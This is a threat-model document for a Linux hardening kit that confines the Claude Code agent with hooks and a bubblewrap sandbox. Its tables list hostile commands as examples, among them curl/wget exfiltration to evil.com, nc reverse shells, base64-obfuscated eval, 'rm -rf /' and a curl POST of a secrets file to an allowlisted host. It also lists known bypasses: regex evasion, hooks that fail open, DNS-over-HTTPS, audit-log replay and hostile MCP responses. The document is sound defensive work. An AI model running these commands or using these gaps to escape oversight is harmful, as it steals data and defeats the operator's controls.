# Threat Model

This document states honestly **what claude-hardening defends against and what
it does not.** Read this before deploying — it prevents misplaced trust.

## Assumptions

- A single user runs Claude Code on Linux (native or WSL2). bubblewrap (bwrap)
  is installed. The user is the operator and trusts their own intent.
- The threat is the **agent's behavior**, not the operator's. Specifically:
  prompt injection, agent confusion, autonomous mistakes, and (to a lesser
  extent) deliberate manipulation by a determined adversary who knows this
  kit is installed.
- The operator can always run any command themselves by prefixing it with `!`
  in the Claude Code prompt. The kit never restricts the operator.

## Threat tiers

### Tier 1 — Accidents and confusion

An agent that means well but proposes a destructive command, hardcodes a
secret it shouldn't, or reads a credential file it didn't realize was
sensitive.

**Coverage: strong.**

| Threat | Defense |
|---|---|
| Recursive deletion (`rm -rf /`, `rm -rf ~`, `rm -rf .`) | deny-destructive + sandbox-exec (strict mode = read-only FS) |
| Force-deletion via `find -delete` / `find -exec rm` | deny-destructive |
| File truncation, `unlink`, `mv` to `/dev/null` | deny-destructive |
| Direct commits / pushes to `main` | git-guard |
| Force-push, hard reset, history rewrite (`filter-repo`, `filter-branch`) | deny-destructive |
| Permissive chmod (777, 666, group/world writable on sensitive paths) | deny-destructive |
| Reading `.ssh/`, `.aws/`, `.env`, etc. | file-access + sandbox-exec (tmpfs overlay) |
| Hardcoded secrets in source files | secret-scan |

### Tier 2 — Prompt injection (low-to-moderate sophistication)

Adversarial content in a tool response, comment, or document the agent
processes that tries to redirect it into doing something harmful — exfiltrate
data, escalate privileges, modify configs.

**Coverage: strong (with caveats).**

| Threat | Defense |
|---|---|
| `curl evil.com` / `wget evil.com` exfiltration | network-egress (allowlist) |
| Disguised egress via base64-decoded URL, eval substitution | deny-destructive (obfuscation tier) + sandbox-exec `--unshare-net` in strict mode |
| Reverse shell via `nc`, `ssh`, `scp` | network-egress (raw-socket gating) |
| Reading credential files via shell indirection (`eval $(echo Y2F0... | base64 -d)`) | sandbox-exec (OS-level mount, immune to shell tricks) |
| Quote-wrapped destructive commands (`"r""m" -rf /`) | deny-destructive (quote normalization) |
| `sudo` privilege escalation | deny-destructive |
| Shell-RC tampering (`echo evil >> ~/.bashrc`) | deny-destructive |
| Cron tampering (`crontab -e`) | deny-destructive |
| Disguised exfil via MCP server (e.g. notion create_page with secret in content) | mcp-guard (URL allowlist + path block + secret scan on params) |
| Cross-process env-var theft via `/proc/<pid>/environ` | sandbox-exec `--unshare-pid` |
| Embedded secret leak via MCP tool with unusual param name | mcp-guard (always scans string values of meaningful length) |

### Tier 3 — Determined adversary (full source knowledge)

A sophisticated attacker who has read this kit's source and knows the regex
boundaries, the bwrap configuration, the allowlist mechanics, and is
exploiting prompt injection to bypass it.

**Coverage: partial.**

| Threat | Defense | Honest assessment |
|---|---|---|
| Meta-attack on the kit itself (write to `~/.claude/scripts/hooks/`, policy files, `command-allowlist.json`, audit log) | file-access (DEFAULT_BLOCKED_ABSOLUTE includes all of them) + sandbox-exec (tmpfs/ro-bind in sandbox) + mcp-guard (same paths blocked on the MCP surface as of v0.4.0) | Covered as of v0.3.0 for Bash/file surfaces; the MCP surface was closed in v0.4.0 (previously an MCP filesystem tool could rewrite the config). The kit is bootstrapped by the operator outside an agent session — no agent path can modify it. |
| Tamper with audit log to cover tracks | audit-log (SHA-256 hash chain) + file-access (writes blocked) | Tamper-evident, not tamper-proof. `scripts/verify-audit.js` detects modifications. The file itself can't be written by an agent via tool calls but a sufficiently capable sandbox escape could touch it. |
| Exfiltration through allowlisted destinations (POST a secret to `api.github.com`) | secret-scan on Write/Edit + mcp-guard content scan | **Partial.** The kit gates *destinations* by hostname; it does not inspect *what is sent* to an allowlisted destination. `curl -d @secrets.txt https://api.github.com/gists` is not blocked. Keep the allowlist tight. |
| DNS-over-HTTPS exfil through allowlisted DoH provider | network-egress (warns when known DoH host on allowlist) | **Warning, not block.** Operator must decide whether to allow DoH providers; the kit surfaces the channel exists. Set `allowDohProviders: true` in `network-allowlist.json` to suppress. |
| Allowlist-domain dynamic DNS (resolve `example.com` to attacker's IP) | network-egress checks domain, not IP | **Not covered.** If the operator allowlists a domain the attacker controls, all bets are off. |
| Sandbox escape via kernel bug | bwrap + `--unshare-{net,pid}` | Trusts the kernel. A kernel CVE could break isolation. Not unique to this kit. |
| Hostile MCP server returning malicious content the agent then uses (response-side exfil) | None | **Not covered.** This is roadmap (PostToolUse response scanning). For now, vet your MCP servers. |
| Replay attack on audit log (re-pasting a valid prior chain) | Hash chain | **Not detected.** Re-pasting bytes verbatim doesn't break the chain. Only mutations are detected. |

## Architectural limits we accept

These are scope decisions, not bugs:

1. **The hooks are user-space.** They cannot defend against an exploit that
   bypasses Claude Code's hook dispatcher itself. Claude Code's integrity is a
   prerequisite. (If Claude Code is compromised, no user-space tool can save
   you.)

2. **Regex is a fragile substrate** for the non-sandbox layers
   (`deny-destructive`, `network-egress`, `secret-scan`, `file-access`'s Bash
   path extraction). A determined adversary with knowledge of the regexes can
   probably craft an evasion. The sandbox layer (`sandbox-exec`) is OS-level
   and is the kit's strongest claim.

3. **macOS is not protected at the OS level.** bwrap is Linux-only. On macOS
   the kit falls back to regex layers only, with no sandbox. Future work could
   add Apple's native sandboxing (sandbox-exec(1) profiles).

4. **Performance overhead is real.** ~250ms latency added per Bash call from
   the 4–5 Node hooks running serially. Acceptable for interactive use, less
   acceptable for high-throughput automation.

5. **The allowlist model is necessarily coarse.** Per-domain trust is
   approximate — `github.com` is huge and many things on it could exfil data.
   Keep the allowlist minimal.

6. **Hooks fail open on unexpected input** (malformed JSON, empty stdin, bwrap
   test errors). This is an explicit UX/robustness choice: never block the
   agent due to an internal hook bug. The trade-off is that an adversary who
   can engineer the malformed input gets a pass. See the audit log to spot
   patterns.

7. **No cross-session state.** Each session starts fresh. We don't track
   "this agent has tried 50 blocked commands in 5 minutes" — rate limiting is
   roadmap.

## Operator responsibilities

The kit relies on the operator to:

- Keep `~/.claude/network-allowlist.json` **as short as possible**.
- Run `node scripts/verify-audit.js` periodically (or before any sensitive
  review) to check audit log integrity.
- Read block messages and not blindly add domains/paths/MCP tools to
  exceptions when an agent gets blocked.
- Treat allowlisted destinations as trusted — if you allowlist a third
  party that gets compromised, the kit cannot save you.
- Keep bwrap installed and functional. Without it, you have regex-only
  protection, which is much weaker.
- Keep `~/.claude/command-allowlist.json` **minimal and specific**. Every entry
  is a command the agent may run past the guards. Prefer exact `allowedCommands`
  over `allowedPatterns`; a loose pattern (e.g. bare `curl`) is a blanket hole.
  Add entries only via `!`-run `allow-command` or by editing the file yourself —
  never delegate that to the agent (it is write-protected precisely so you
  can't be tricked into it). For a genuine one-off, `! <command>` is safer than
  a lasting allowlist entry.

## Reporting a bypass

If you find a way to break any defense documented above, please report via
the process in [SECURITY.md](SECURITY.md).
